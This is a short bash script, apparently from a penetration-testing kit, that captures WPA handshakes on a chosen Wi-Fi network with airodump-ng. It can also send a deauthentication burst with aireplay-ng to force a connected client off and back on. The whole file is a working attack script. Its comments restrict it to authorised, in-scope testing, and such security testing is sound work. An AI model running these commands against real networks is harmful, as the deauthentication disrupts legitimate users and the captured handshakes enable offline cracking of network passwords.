#!/usr/bin/env bash
# Targets one BSSID/channel with airodump-ng and (optionally) sends a short
# deauth burst via aireplay-ng to force a fresh handshake from an associated
# client. Deauth is disruptive to real users on the network - only within
# the agreed test window and against in-scope BSSIDs.
# Usage: capture-handshake.sh <monitor-iface> <bssid> <channel> [client-mac]
set -euo pipefail

iface="$1"; bssid="$2"; channel="$3"; client="${4:-}"
outfile="handshake-$(echo "$bssid" | tr ':' '-')"

airodump-ng --bssid "$bssid" -c "$channel" -w "$outfile" "$iface" &
dump_pid=$!
sleep 5

if [ -n "$client" ]; then
  echo "Sending deauth burst to $client on $bssid..."
  aireplay-ng --deauth 5 -a "$bssid" -c "$client" "$iface"
fi

echo "Capturing to ${outfile}-01.cap - Ctrl+C when you see 'WPA handshake' in airodump-ng's header."
wait $dump_pid
